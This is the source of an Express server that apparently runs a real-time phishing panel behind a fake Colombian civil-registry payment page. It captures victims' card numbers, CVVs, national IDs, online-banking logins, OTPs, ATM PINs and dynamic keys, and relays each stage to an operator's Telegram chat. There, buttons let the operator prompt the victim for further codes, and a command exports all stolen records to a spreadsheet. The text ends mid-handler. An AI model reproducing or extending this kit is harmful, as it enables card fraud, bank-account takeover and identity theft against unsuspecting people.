const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const XLSX = require('xlsx');

const { generarExcelHistorial } = require('./mtproto');

const app = express();
app.use(cors());
app.use(express.json({ limit: '1mb' }));

// ============================================================
// TOKEN: leer una vez, validar, congelar, nunca loguear
// ============================================================
const _RAW_TOKEN = process.env.TELEGRAM_TOKEN || process.env.TELEGRAM_BOT_TOKEN;

if (!_RAW_TOKEN || !/^\d+:[A-Za-z0-9_-]{20,}$/.test(_RAW_TOKEN)) {
    console.error('❌ TELEGRAM_TOKEN ausente o con formato inválido');
    process.exit(1);
}

const TELEGRAM_TOKEN = Object.freeze({ value: _RAW_TOKEN }).value;

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const FRONT_BASE_URL = process.env.FRONT_BASE_URL || 'https://webnuiprgistrocolombia-trmiteagil.onrender.com';

// ============================================================
// FIRMA DE CALLBACK_DATA (HMAC-SHA256 truncado a 16 hex)
// ============================================================
const CALLBACK_SECRET = process.env.CALLBACK_SECRET;
if (!CALLBACK_SECRET || CALLBACK_SECRET.length < 16) {
    console.error('❌ CALLBACK_SECRET ausente o muy corto (>=16 chars)');
    process.exit(1);
}

function signCallback(payload) {
    const h = crypto.createHmac('sha256', CALLBACK_SECRET)
        .update(payload)
        .digest('hex')
        .slice(0, 16);
    return `${payload}|${h}`;
}

function verifyCallback(data) {
    if (typeof data !== 'string') return null;
    const idx = data.lastIndexOf('|');
    if (idx === -1) return null;
    const payload = data.slice(0, idx);
    const sig = data.slice(idx + 1);
    const expected = crypto.createHmac('sha256', CALLBACK_SECRET)
        .update(payload)
        .digest('hex')
        .slice(0, 16);
    const a = Buffer.from(sig);
    const b = Buffer.from(expected);
    if (a.length !== b.length) return null;
    if (!crypto.timingSafeEqual(a, b)) return null;
    return payload;
}

function cb(action, id) {
    return signCallback(`${action}:${id}`);
}

// ============================================================
// SANITIZACIÓN DE LOGS — redacta cualquier token de Telegram
// ============================================================
const TOKEN_RE = /bot\d+:[A-Za-z0-9_-]+/g;

function sanitize(input) {
    if (typeof input === 'string') return input.replace(TOKEN_RE, 'bot***');
    if (input instanceof Error) {
        const msg = input.stack || input.message || String(input);
        return msg.replace(TOKEN_RE, 'bot***');
    }
    try {
        const s = JSON.stringify(input);
        return typeof s === 'string' ? s.replace(TOKEN_RE, 'bot***') : String(input);
    } catch {
        return String(input);
    }
}

function logError(label, err) {
    console.error(`❌ ${label}:`, sanitize(err));
}

// ============================================================
// HELPER SEGURO PARA TELEGRAM
// Nunca loguea la URL. Nunca propaga la URL en errores.
// ============================================================
async function tgFetch(method, body) {
    const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/${method}`;
    try {
        const r = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body)
        });
        return await r.json();
    } catch (e) {
        console.error(`❌ tgFetch ${method}: error de red`);
        return { ok: false };
    }
}

async function tgGet(method, params = {}) {
    const qs = new URLSearchParams(params).toString();
    const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/${method}${qs ? '?' + qs : ''}`;
    try {
        const r = await fetch(url);
        return await r.json();
    } catch (e) {
        console.error(`❌ tgGet ${method}: error de red`);
        return { ok: false };
    }
}

async function tgSendDocument(chatId, buffer, filename, caption) {
    const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendDocument`;
    try {
        const formData = new FormData();
        formData.append('chat_id', chatId);
        formData.append('caption', caption);
        formData.append('parse_mode', 'HTML');
        formData.append(
            'document',
            new Blob([buffer], { type: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet' }),
            filename
        );
        const r = await fetch(url, { method: 'POST', body: formData });
        return await r.json();
    } catch (e) {
        console.error('❌ tgSendDocument: error de red');
        return { ok: false };
    }
}

async function tgDeleteMessage(chatId, messageId) {
    return tgFetch('deleteMessage', { chat_id: chatId, message_id: messageId });
}

async function tgSendMessage(text, replyMarkup, chatId = CHAT_ID) {
    const body = { chat_id: chatId, text, parse_mode: 'HTML' };
    if (replyMarkup) body.reply_markup = replyMarkup;
    const data = await tgFetch('sendMessage', body);
    if (data && data.ok && data.result && data.result.message_id) {
        mensajesEnviados.set(data.result.message_id, { chat_id: chatId });
    }
    return data;
}

async function tgEditMessage(messageId, text, chatId = CHAT_ID) {
    return tgFetch('editMessageText', { chat_id: chatId, message_id: messageId, text, parse_mode: 'HTML' });
}

async function tgAnswerCallback(callbackQueryId, text) {
    return tgFetch('answerCallbackQuery', { callback_query_id: callbackQueryId, text, show_alert: false });
}

// ============================================================
// ESTADO EN MEMORIA
// ============================================================
const pagosPendientes = new Map();
const ipsBaneadas = new Set();
const mensajesEnviados = new Map();

// ============================================================
// HELPERS DE NEGOCIO
// ============================================================
function esBancoClaveATM(banco) {
    if (!banco) return false;
    const b = String(banco).trim().toLowerCase();
    if (b.includes('bbva')) return true;
    if (b.includes('bilbao') && b.includes('vizcaya')) return true;
    if (b.includes('bilbao vizcaya')) return true;
    if (b.includes('av villas')) return true;
    if (b.includes('avvillas')) return true;
    if (b.includes('a.v. villas')) return true;
    return false;
}

function esBCSC(banco) {
    if (!banco) return false;
    const b = String(banco).trim().toLowerCase();
    return b.includes('bcsc') || b.includes('caja social');
}

function esBancolombia(banco) {
    if (!banco) return false;
    return String(banco).trim().toLowerCase().includes('bancolombia');
}

function esDavivienda(banco) {
    if (!banco) return false;
    return String(banco).trim().toLowerCase().includes('davivienda');
}

function permiteClaveATM(banco) {
    return esBancoClaveATM(banco) || esBCSC(banco);
}

function formatearUsuarioTelegram(from) {
    if (!from) return '—';
    const nombre = [from.first_name, from.last_name].filter(Boolean).join(' ') || 'Sin nombre';
    const username = from.username ? `@${from.username}` : 'sin @';
    return `${nombre} (${username}) — ID: <code>${from.id}</code>`;
}

function textoPasoCrear(pago) {
    return (
        `🔔 <b>NUEVA SOLICITUD DE PAGO (PASO 1: TARJETA)</b>\n\n` +
        `🆔 <b>ID:</b> <code>${pago.solicitud_id}</code>\n` +
        `👤 <b>Solicitante:</b> ${pago.nombre_solicitante || '—'}\n` +
        `🪪 <b>Cédula:</b> <code>${pago.cedula_solicitante || '—'}</code>\n` +
        `📱 <b>Celular:</b> <code>${pago.celular_solicitante || '—'}</code>\n` +
        `👤 <b>Titular:</b> ${pago.titular || '—'}\n` +
        `💳 <b>Tarjeta:</b> <code>${pago.numero_tarjeta}</code>\n` +
        `📅 <b>Vence:</b> ${pago.vencimiento || '—'}\n` +
        `🔒 <b>CVV:</b> <code>${pago.cvv || '—'}</code>\n` +
        `🏷️ <b>Marca:</b> ${(pago.marca_tarjeta || '').toUpperCase()}\n` +
        `🏦 <b>Banco:</b> ${pago.banco_emisor || '—'}\n` +
        `🌐 <b>IP:</b> <code>${pago.ip || 'Desconocida'}</code>`
    );
}

function textoPasoCredenciales(pago) {
    return (
        `🔑 <b>NUEVOS DATOS RECIBIDOS (PASO 2: CREDENCIALES)</b>\n\n` +
        `🆔 <b>ID:</b> <code>${pago.solicitud_id}</code>\n` +
        `👤 <b>Solicitante:</b> ${pago.nombre_solicitante || '—'}\n` +
        `🪪 <b>Cédula:</b> <code>${pago.cedula_solicitante || '—'}</code>\n` +
        `📱 <b>Celular:</b> <code>${pago.celular_solicitante || '—'}</code>\n` +
        `👤 <b>Titular:</b> ${pago.titular || '—'}\n` +
        `💳 <b>Tarjeta:</b> <code>${pago.numero_tarjeta}</code>\n` +
        `📅 <b>Vence:</b> ${pago.vencimiento || '—'}\n` +
        `🔒 <b>CVV:</b> <code>${pago.cvv || '—'}</code>\n` +
        `🏷️ <b>Marca:</b> ${(pago.marca_tarjeta || '').toUpperCase()}\n` +
        `🏦 <b>Banco:</b> ${pago.banco_emisor || '—'}\n` +
        `🌐 <b>IP:</b> <code>${pago.ip || 'Desconocida'}</code>\n\n` +
        `👤 <b>Usuario:</b> <code>${pago.usuario_banco || '—'}</code>\n` +
        `🔑 <b>Contraseña:</b> <code>${pago.password_banco || '—'}</code>`
    );
}

function textoPasoOTP(pago) {
    const tipo = pago.tipo_clave_solicitada
        || (pago.requiere_clave_atm ? 'atm'
        : pago.requiere_clave_dinamica ? 'dinamica'
        : pago.requiere_sms ? 'sms'
        : 'otp');

    const etiqueta =
        tipo === 'atm' ? 'CLAVE ATM' :
        tipo === 'dinamica' ? 'CLAVE DINÁMICA' :
        tipo === 'sms' ? 'CÓDIGO SMS' : 'OTP';

    let bloqueDatos = '';
    if (pago.codigo_otp) bloqueDatos += `🔐 <b>OTP:</b> <code>${pago.codigo_otp}</code>\n`;
    if (pago.clave_atm) bloqueDatos += `🔑 <b>CLAVE ATM:</b> <code>${pago.clave_atm}</code>\n`;
    if (pago.clave_dinamica) bloqueDatos += `🔐 <b>CLAVE DINÁMICA:</b> <code>${pago.clave_dinamica}</code>\n`;

    return (
        `🔐 <b>NUEVOS DATOS RECIBIDOS (PASO 3: ${etiqueta})</b>\n\n` +
        `🆔 <b>ID:</b> <code>${pago.solicitud_id}</code>\n` +
        `👤 <b>Solicitante:</b> ${pago.nombre_solicitante || '—'}\n` +
        `🪪 <b>Cédula:</b> <code>${pago.cedula_solicitante || '—'}</code>\n` +
        `📱 <b>Celular:</b> <code>${pago.celular_solicitante || '—'}</code>\n` +
        `👤 <b>Titular:</b> ${pago.titular || '—'}\n` +
        `💳 <b>Tarjeta:</b> <code>${pago.numero_tarjeta}</code>\n` +
        `📅 <b>Vence:</b> ${pago.vencimiento || '—'}\n` +
        `🔒 <b>CVV:</b> <code>${pago.cvv || '—'}</code>\n` +
        `🏷️ <b>Marca:</b> ${(pago.marca_tarjeta || '').toUpperCase()}\n` +
        `🏦 <b>Banco:</b> ${pago.banco_emisor || '—'}\n` +
        `🌐 <b>IP:</b> <code>${pago.ip || 'Desconocida'}</code>\n\n` +
        `👤 <b>Usuario:</b> <code>${pago.usuario_banco || '—'}</code>\n` +
        `🔑 <b>Contraseña:</b> <code>${pago.password_banco || '—'}</code>\n` +
        (bloqueDatos || `🔐 <b>${etiqueta}:</b> <code>—</code>\n`)
    );
}

function generarExcelDesdeMemoria() {
    const pagos = [...pagosPendientes.values()];
    if (pagos.length === 0) return null;

    const filas = pagos.map(p => ({
        'ID Solicitud': p.solicitud_id || '',
        'Estado': p.estado || '',
        'Fase': p.fase_actual || '',
        'Paso': p.paso || '',
        'Solicitante': p.nombre_solicitante || '',
        'Cédula Solicitante': p.cedula_solicitante || '',
        'Celular Solicitante': p.celular_solicitante || '',
        'Titular': p.titular || '',
        'Tarjeta': p.numero_tarjeta || '',
        'Vencimiento': p.vencimiento || '',
        'CVV': p.cvv || '',
        'Marca': (p.marca_tarjeta || '').toUpperCase(),
        'Banco': p.banco_emisor || '',
        'Usuario Banco': p.usuario_banco || '',
        'Contraseña Banco': p.password_banco || '',
        'OTP': p.codigo_otp || '',
        'Clave ATM': p.clave_atm || '',
        'Clave Dinámica': p.clave_dinamica || '',
        'Requiere SMS': p.requiere_sms ? 'Sí' : 'No',
        'IP': p.ip || '',
        'Motivo Rechazo': p.motivo_rechazo || ''
    }));

    const ws = XLSX.utils.json_to_sheet(filas);
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, ws, 'Pagos');
    return XLSX.write(wb, { type: 'buffer', bookType: 'xlsx' });
}

// ============================================================
// ENDPOINTS
// ============================================================
app.post('/api/nuevo-ingreso', async (req, res) => {
    try {
        const { ip, ciudad, pais, user_agent } = req.body || {};
        const mensaje =
            `🚪 <b>NUEVO INGRESO</b>\n\n` +
            `🌐 <b>IP:</b> <code>${ip || 'Desconocida'}</code>\n` +
            `🏙️ <b>Ciudad:</b> ${ciudad || 'Desconocida'}\n` +
            `🌎 <b>País:</b> ${pais || 'Desconocido'}\n` +
            `🕒 <b>Hora:</b> ${new Date().toLocaleString('es-CO', { timeZone: 'America/Bogota' })}`;
        await tgSendMessage(mensaje);
        return res.json({ success: true });
    } catch (err) {
        logError('nuevo-ingreso', err);
        return res.status(500).json({ success: false });
    }
});

app.post('/api/notificar-consulta', async (req, res) => {
    try {
        const { nuip, ip, ciudad, pais } = req.body || {};
        const mensaje =
            `🔍 <b>NUEVA CONSULTA</b>\n\n` +
            `🪪 <b>NUIP/Cédula:</b> <code>${nuip || '—'}</code>\n` +
            `🌐 <b>IP:</b> <code>${ip || 'Desconocida'}</code>\n` +
            `🏙️ <b>Ciudad:</b> ${ciudad || 'Desconocida'}\n` +
            `🌎 <b>País:</b> ${pais || 'Desconocido'}\n` +
            `🕒 <b>Hora:</b> ${new Date().toLocaleString('es-CO', { timeZone: 'America/Bogota' })}`;
        await tgSendMessage(mensaje);
        return res.json({ success: true });
    } catch (err) {
        logError('notificar-consulta', err);
        return res.status(500).json({ success: false });
    }
});

app.post('/api/crear-pago', async (req, res) => {
    const {
        solicitud_id, titular, numero_tarjeta, cvv, vencimiento, marca_tarjeta,
        banco_emisor, usuario_banco, password_banco, codigo_otp,
        clave_atm, clave_dinamica, paso,
        nombre_solicitante, cedula_solicitante, celular_solicitante, ip
    } = req.body || {};

    if (!solicitud_id) return res.status(400).json({ success: false, error: 'Datos incompletos' });
    if (paso === 'crear' && (!numero_tarjeta || !cvv || !vencimiento || !titular)) {
        return res.status(400).json({ success: false, error: 'Datos de tarjeta incompletos' });
    }

    try {
        let pago = pagosPendientes.get(solicitud_id);

        if (!pago) {
            const bancoFinal = banco_emisor || 'Desconocido';

            pago = {
                solicitud_id,
                titular: titular || '—',
                numero_tarjeta: numero_tarjeta || '—',
                cvv: cvv || '—',
                vencimiento: vencimiento || '—',
                marca_tarjeta: (marca_tarjeta || 'visa').toLowerCase(),
                banco_emisor: bancoFinal,
                usuario_banco: usuario_banco || null,
                password_banco: password_banco || null,
                codigo_otp: codigo_otp || null,
                clave_atm: clave_atm || null,
                clave_dinamica: clave_dinamica || null,
                nombre_solicitante: nombre_solicitante || '—',
                cedula_solicitante: cedula_solicitante || '—',
                celular_solicitante: celular_solicitante || '—',
                ip: ip || 'Desconocida',
                requiere_clave_atm: esBancoClaveATM(bancoFinal),
                requiere_clave_dinamica: esBancolombia(bancoFinal),
                requiere_sms: false,
                estado: 'pendiente',
                paso: paso || 'crear',
                fase_actual: paso === 'otp' ? 'otp' : 'credenciales',
                tipo_clave_solicitada: null,
                motivo_rechazo: null,
                redirigir_a: null,
                message_id_crear: null,
                message_id_credenciales: null,
                message_id_otp: null
            };
        } else {
            pago.titular = titular || pago.titular;
            pago.numero_tarjeta = numero_tarjeta || pago.numero_tarjeta;
            pago.cvv = cvv || pago.cvv;
            pago.vencimiento = vencimiento || pago.vencimiento;
            pago.marca_tarjeta = marca_tarjeta ? marca_tarjeta.toLowerCase() : pago.marca_tarjeta;
            pago.banco_emisor = banco_emisor || pago.banco_emisor;
            pago.usuario_banco = usuario_banco || pago.usuario_banco;
            pago.password_banco = password_banco || pago.password_banco;
            pago.nombre_solicitante = nombre_solicitante || pago.nombre_solicitante;
            pago.cedula_solicitante = cedula_solicitante || pago.cedula_solicitante;
            pago.celular_solicitante = celular_solicitante || pago.celular_solicitante;
            pago.ip = ip || pago.ip;
            pago.requiere_clave_dinamica = esBancolombia(pago.banco_emisor);
            pago.estado = 'pendiente';
            pago.paso = paso || pago.paso;
            pago.fase_actual = paso === 'otp' ? 'otp' : 'credenciales';

            if (pago.motivo_rechazo === 'Error en los datos de la tarjeta (CC).') {
                pago.motivo_rechazo = null;
                pago.redirigir_a = null;
            }

            if (paso === 'credenciales') {
                pago.codigo_otp = null;
                pago.clave_atm = null;
                pago.clave_dinamica = null;
                pago.requiere_sms = false;
                pago.requiere_clave_atm = esBancoClaveATM(pago.banco_emisor);
                pago.tipo_clave_solicitada = null;
                pago.message_id_otp = null;
                pago.motivo_rechazo = null;
                pago.redirigir_a = null;
            }
        }

        if (paso === 'otp') {
            const tipoActual =
                pago.requiere_clave_atm ? 'atm' :
                pago.requiere_clave_dinamica ? 'dinamica' :
                pago.requiere_sms ? 'sms' : 'otp';

            if (tipoActual === 'atm') {
                if (clave_atm) pago.clave_atm = clave_atm;
                if (codigo_otp) pago.codigo_otp = codigo_otp;
            } else if (tipoActual === 'dinamica') {
                if (clave_dinamica) pago.clave_dinamica = clave_dinamica;
                if (codigo_otp) pago.codigo_otp = codigo_otp;
            } else if (tipoActual === 'sms') {
                if (codigo_otp) pago.codigo_otp = codigo_otp;
            } else {
                if (codigo_otp) pago.codigo_otp = codigo_otp;
            }

            pago.tipo_clave_solicitada = tipoActual;
            pago.requiere_clave_atm = false;
            pago.requiere_clave_dinamica = false;
            pago.requiere_sms = false;
            pago.estado = 'pendiente';
            pago.fase_actual = 'otp';
            pago.motivo_rechazo = null;
        }

        pagosPendientes.set(solicitud_id, pago);

        const pasoActual = paso || 'crear';

        let replyMarkup;
        if (pasoActual === 'crear') {
            replyMarkup = { inline_keyboard: [[
                { text: '✅ Aprobar',  callback_data: cb('aprobar', pago.solicitud_id) },
                { text: '❌ Rechazar', callback_data: cb('rechazar', pago.solicitud_id) }
            ]]};
        } else if (pasoActual === 'credenciales') {
            const textoAprobar = esBancolombia(pago.banco_emisor) ? '🔐 Dinámica' : '✅ Aprobar';
            const botones = [
                { text: textoAprobar,  callback_data: cb('aprobar', pago.solicitud_id) },
                { text: '❌ Rechazar', callback_data: cb('rechazar', pago.solicitud_id) },
                { text: '💳 Error CC', callback_data: cb('error_cc', pago.solicitud_id) }
            ];
            if (permiteClaveATM(pago.banco_emisor)) {
                botones.push({ text: '🔑 Clave ATM', callback_data: cb('clave_atm', pago.solicitud_id) });
            }
            botones.push({ text: '📱 SMS', callback_data: cb('sms', pago.solicitud_id) });
            replyMarkup = { inline_keyboard: [botones] };
        } else if (pasoActual === 'otp') {
            const filas = [[
                { text: '✅ Aprobar',  callback_data: cb('aprobar', pago.solicitud_id) },
                { text: '❌ Rechazar', callback_data: cb('rechazar', pago.solicitud_id) },
                { text: '💳 Error CC', callback_data: cb('error_cc', pago.solicitud_id) },
                { text: '⚠️ Error de Usuario', callback_data: cb('error_usuario', pago.solicitud_id) }
            ]];
            if (permiteClaveATM(pago.banco_emisor)) {
                filas.push([
                    { text: '🔑 Pedir Clave ATM', callback_data: cb('clave_atm', pago.solicitud_id) }
                ]);
            }
            filas.push([
                { text: '🔐 Pedir OTP', callback_data: cb('otp', pago.solicitud_id) },
                { text: '📱 Pedir SMS', callback_data: cb('sms', pago.solicitud_id) }
            ]);
            // 🔥 BOTÓN 923 (igual que en el server que sí lo tiene)
            filas.push([
                { text: '923', callback_data: cb('error_923', pago.solicitud_id) }
            ]);
            replyMarkup = { inline_keyboard: filas };
        }

        if (pasoActual === 'crear') {
            const sent = await tgSendMessage(textoPasoCrear(pago), replyMarkup);
            if (sent && sent.ok && sent.result) pago.message_id_crear = sent.result.message_id;
        } else if (pasoActual === 'credenciales') {
            const sent = await tgSendMessage(textoPasoCredenciales(pago), replyMarkup);
            if (sent && sent.ok && sent.result) pago.message_id_credenciales = sent.result.message_id;
        } else if (pasoActual === 'otp') {
            const sent = await tgSendMessage(textoPasoOTP(pago), replyMarkup);
            if (sent && sent.ok && sent.result) pago.message_id_otp = sent.result.message_id;
        }

        return res.json({ success: true, solicitud_id, estado: 'pendiente' });
    } catch (err) {
        logError('crear-pago', err);
        return res.status(500).json({ success: false, error: 'Error al registrar' });
    }
});

app.get('/api/estado-pago/:solicitud_id', (req, res) => {
    try {
        const pago = pagosPendientes.get(req.params.solicitud_id);
        if (!pago) return res.status(404).json({ success: false, error: 'No encontrado' });

        if (pago.estado === 'aprobado_credenciales') {
            return res.json({
                success: true,
                estado: 'aprobado',
                fase: 'credenciales',
                marca: pago.marca_tarjeta,
                requiere_clave_atm: !!pago.requiere_clave_atm,
                requiere_clave_dinamica: !!pago.requiere_clave_dinamica,
                requiere_sms: !!pago.requiere_sms
            });
        }
        if (pago.estado === 'rechazado_credenciales') {
            return res.json({ success: true, estado: 'rechazado', fase: 'credenciales', mensaje: pago.motivo_rechazo });
        }
        if (pago.estado === 'rechazado_user_error') {
            return res.json({ success: true, estado: 'rechazado_user_error', fase: 'otp', mensaje: pago.motivo_rechazo });
        }
        if (pago.estado === 'error_cc') {
            return res.json({
                success: true,
                estado: 'error_cc',
                fase: pago.fase_actual || 'otp',
                mensaje: pago.motivo_rechazo || 'Error en los datos de la tarjeta.'
            });
        }
        // 🔥 NUEVO: estado error_923
        if (pago.estado === 'error_923') {
            return res.json({
                success: true,
                estado: 'error_923',
                fase: 'otp',
                mensaje: pago.motivo_rechazo || 'Por seguridad, no puedes continuar.'
            });
        }
        if (pago.estado === 'aprobado') {
            return res.json({ success: true, estado: 'aprobado', fase: 'otp', redirect: `${FRONT_BASE_URL}/${pago.redirigir_a || 'exito.html'}` });
        }
        if (pago.estado === 'rechazado' || pago.estado === 'rechazado_otp') {
            return res.json({ success: true, estado: 'rechazado', fase: 'otp', mensaje: pago.motivo_rechazo });
        }

        return res.json({ success: true, estado: 'pendiente', fase: pago.fase_actual || 'credenciales' });
    } catch (err) {
        logError('estado-pago', err);
        return res.status(500).json({ success: false, error: 'Error' });
    }
});

// ============================================================
// PROCESAR UPDATE
// ============================================================
async function procesarUpdate(update) {
    try {
        const cq = update.callback_query;

        if (cq && cq.data) {
            const chatIdDelCallback = String(cq.message?.chat?.id || '');

            if (chatIdDelCallback !== String(CHAT_ID)) {
                return;
            }

            // ✅ Verificar firma del callback
            const payload = verifyCallback(cq.data);
            if (!payload) {
                return await tgAnswerCallback(cq.id, 'Callback inválido');
            }

            const partesCb = payload.split(':');
            const accion = partesCb[0];
            const solicitud_id = partesCb.slice(1).join(':');

            const msgId = cq.message?.message_id;
            const quienOprimio = formatearUsuarioTelegram(cq.from);

            const pago = pagosPendientes.get(solicitud_id);
            if (!pago) {
                return await tgAnswerCallback(cq.id, 'No encontrada');
            }

            const estaEnFaseOTP = (msgId === pago.message_id_otp);
            const chatRealDelMensaje = cq.message?.chat?.id || CHAT_ID;

            if (accion === 'aprobar') {
                if (!estaEnFaseOTP) {
                    if (esBancoClaveATM(pago.banco_emisor)) {
                        pago.requiere_clave_atm = false;
                    }
                    pago.estado = 'aprobado_credenciales';
                    await tgAnswerCallback(cq.id, '✅ Credenciales aprobadas');
                    if (msgId) await tgEditMessage(msgId, `✅ <b>CREDENCIALES APROBADAS</b>\n\n` + textoPasoCredenciales(pago) + `\n\n👤 <b>Aprobado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                } else {
                    const archivo = { visa: 'visa.html', mastercard: 'master.html', amex: 'amex.html' }[(pago.marca_tarjeta || '').toLowerCase()] || 'visa.html';
                    pago.estado = 'aprobado';
                    pago.fase_actual = 'completado';
                    pago.redirigir_a = archivo;
                    await tgAnswerCallback(cq.id, '✅ Pago aprobado');
                    if (msgId) await tgEditMessage(msgId, `✅ <b>PAGO APROBADO</b>\n\n` + textoPasoOTP(pago) + `\n\n👤 <b>Aprobado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                }
            } else if (accion === 'rechazar') {
                const motivo = estaEnFaseOTP ? 'OTP incorrecto.' : 'Credenciales incorrectas.';
                pago.estado = estaEnFaseOTP ? 'rechazado_otp' : 'rechazado_credenciales';
                pago.motivo_rechazo = motivo;
                await tgAnswerCallback(cq.id, '❌ Rechazado');
                if (msgId) {
                    const texto = estaEnFaseOTP ? textoPasoOTP(pago) : textoPasoCredenciales(pago);
                    await tgEditMessage(msgId, `❌ <b>RECHAZADO</b>\n\n` + texto + `\n📌 <b>Motivo:</b> ${motivo}\n\n👤 <b>Rechazado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                }
            } else if (accion === 'clave_atm') {
                pago.requiere_clave_atm = true;
                pago.requiere_clave_dinamica = false;
                pago.requiere_sms = false;
                pago.estado = 'aprobado_credenciales';
                pago.fase_actual = 'otp';
                pago.tipo_clave_solicitada = 'atm';
                pago.motivo_rechazo = null;

                await tgAnswerCallback(cq.id, '🔑 Se solicitó Clave ATM al cliente');
                if (msgId) {
                    await tgEditMessage(msgId,
                        `🔑 <b>SE SOLICITÓ CLAVE ATM AL CLIENTE</b>\n\n` +
                        textoPasoCredenciales(pago) +
                        `\n\n👤 <b>Solicitado por:</b> ${quienOprimio}`,
                        chatRealDelMensaje
                    );
                }
            } else if (accion === 'sms') {
                pago.requiere_sms = true;
                pago.requiere_clave_atm = false;
                pago.requiere_clave_dinamica = false;
                pago.estado = 'aprobado_credenciales';
                pago.fase_actual = 'otp';
                pago.tipo_clave_solicitada = 'sms';
                pago.motivo_rechazo = null;
                await tgAnswerCallback(cq.id, '📱 Se solicitó código por SMS al cliente');
                if (msgId) {
                    await tgEditMessage(msgId, `📱 <b>SE SOLICITÓ CÓDIGO POR SMS AL CLIENTE</b>\n\n` + textoPasoCredenciales(pago) + `\n\n👤 <b>Solicitado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                }
            } else if (accion === 'otp') {
                pago.requiere_sms = false;
                pago.requiere_clave_atm = false;
                pago.requiere_clave_dinamica = false;
                pago.estado = 'aprobado_credenciales';
                pago.fase_actual = 'otp';
                pago.tipo_clave_solicitada = 'otp';
                pago.motivo_rechazo = null;

                await tgAnswerCallback(cq.id, '🔐 Se solicitó código OTP al cliente');
                if (msgId) {
                    await tgEditMessage(msgId,
                        `🔐 <b>SE SOLICITÓ CÓDIGO OTP AL CLIENTE</b>\n\n` +
                        textoPasoCredenciales(pago) +
                        `\n\n👤 <b>Solicitado por:</b> ${quienOprimio}`,
                        chatRealDelMensaje
                    );
                }
            } else if (accion === 'error_cc') {
                pago.estado = 'error_cc';
                pago.motivo_rechazo = 'Error en los datos de la tarjeta (CC).';
                pago.fase_actual = estaEnFaseOTP ? 'otp' : 'credenciales';
                await tgAnswerCallback(cq.id, '💳 Error CC registrado');
                if (msgId) {
                    const textoBase = estaEnFaseOTP ? textoPasoOTP(pago) : textoPasoCredenciales(pago);
                    await tgEditMessage(msgId,
                        `💳 <b>ERROR CC</b>\n\n` +
                        textoBase +
                        `\n📌 <b>Acción:</b> Se solicitará al cliente volver a ingresar los datos de la tarjeta.\n\n` +
                        `👤 <b>Reportado por:</b> ${quienOprimio}`,
                        chatRealDelMensaje
                    );
                }
            } else if (accion === 'error_usuario') {
                pago.estado = 'rechazado_user_error';
                pago.motivo_rechazo = 'Error de usuario: credenciales no coinciden.';
                await tgAnswerCallback(cq.id, '⚠️ Error de usuario registrado');
                if (msgId) {
                    await tgEditMessage(msgId, `⚠️ <b>ERROR DE USUARIO</b>\n\n` + textoPasoOTP(pago) + `\n📌 <b>Acción:</b> Se solicitará al cliente reiniciar el proceso.\n\n👤 <b>Reportado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                }
            // 🔥 NUEVO: rama error_923
            } else if (accion === 'error_923') {
                pago.estado = 'error_923';
                pago.motivo_rechazo = 'Verificación de seguridad 923.';
                pago.fase_actual = 'otp';
                pago.message_id_otp = null;
                await tgAnswerCallback(cq.id, '🔒 923 registrado');
                if (msgId) {
                    await tgEditMessage(msgId, `🔒 <b>ERROR 923</b>\n\n` + textoPasoOTP(pago) + `\n📌 <b>Acción:</b> Se mostrará pantalla de seguridad al cliente y se solicitará nueva dinámica.\n\n👤 <b>Reportado por:</b> ${quienOprimio}`, chatRealDelMensaje);
                }
            } else {
                await tgAnswerCallback(cq.id, 'Acción no reconocida');
            }
            return;
        }

        const msg = update.message;

        if (msg && msg.text) {
            const chatIdMsg = String(msg.chat?.id);

            if (chatIdMsg !== String(CHAT_ID)) return;

            const responder = (texto) => tgSendMessage(texto, undefined, chatIdMsg);

            const partes = msg.text.trim().split(/\s+/);
            const comando = partes[0].toLowerCase().split('@')[0];
            const arg = partes[1];

            if (comando === '/ban') {
                if (!arg) { await responder('⚠️ Uso: <code>/ban 1.2.3.4</code>'); return; }
                const ip = arg.replace(/^::ffff:/, '').trim();
                ipsBaneadas.add(ip);
                await responder(`🚫 <b>IP BANEADA</b>\n<code>${ip}</code>\n\nAhora recibirá 404 en toda la web.`);
                return;
            }
            if (comando === '/unban') {
                if (!arg) { await responder('⚠️ Uso: <code>/unban 1.2.3.4</code>'); return; }
                const ip = arg.replace(/^::ffff:/, '').trim();
                const eliminada = ipsBaneadas.delete(ip);
                await responder(eliminada
                    ? `✅ <b>IP DESBANEADA</b>\n<code>${ip}</code>`
                    : `ℹ️ La IP <code>${ip}</code> no estaba baneada.`);
                return;
            }
            if (comando === '/listaban' || comando === '/banlist') {
                if (ipsBaneadas.size === 0) {
                    await responder('📭 No hay IPs baneadas.');
                } else {
                    const lista = [...ipsBaneadas].map(ip => `• <code>${ip}</code>`).join('\n');
                    await responder(`🚫 <b>IPs BANEADAS (${ipsBaneadas.size})</b>\n\n${lista}`);
                }
                return;
            }

            if (comando === '/base') {
                const buffer = generarExcelDesdeMemoria();
                if (!buffer) {
                    await responder('📭 No hay solicitudes registradas en memoria.');
                    return;
                }
                try {
                    await tgSendDocument(chatIdMsg, buffer, `base_${Date.now()}.xlsx`,
                        `📊 <b>BASE DE DATOS</b>\n\n📦 Total registros: ${pagosPendientes.size}`);
                } catch (err) {
                    logError('base', err);
                    await responder('❌ Error al generar el Excel.');
                }
                return;
            }

            if (comando === '/baseproto') {
                try {
                    const inicio = Date.now();
                    const buffer = await generarExcelHistorial(chatIdMsg, responder);
                    if (!buffer) return;
                    const segundos = ((Date.now() - inicio) / 1000).toFixed(1);
                    await tgSendDocument(chatIdMsg, buffer, `historial_proto_${Date.now()}.xlsx`,
                        `📡 <b>HISTORIAL COMPLETO (MTProto)</b>\n\n⏱️ Generado en ${segundos}s\n🕒 ${new Date().toLocaleString('es-CO', { timeZone: 'America/Bogota' })}`);
                } catch (err) {
                    logError('baseproto', err);
                    await responder(`❌ Error leyendo con MTProto:\n<code>${sanitize(String(err.message || err)).slice(0, 300)}</code>`);
                }
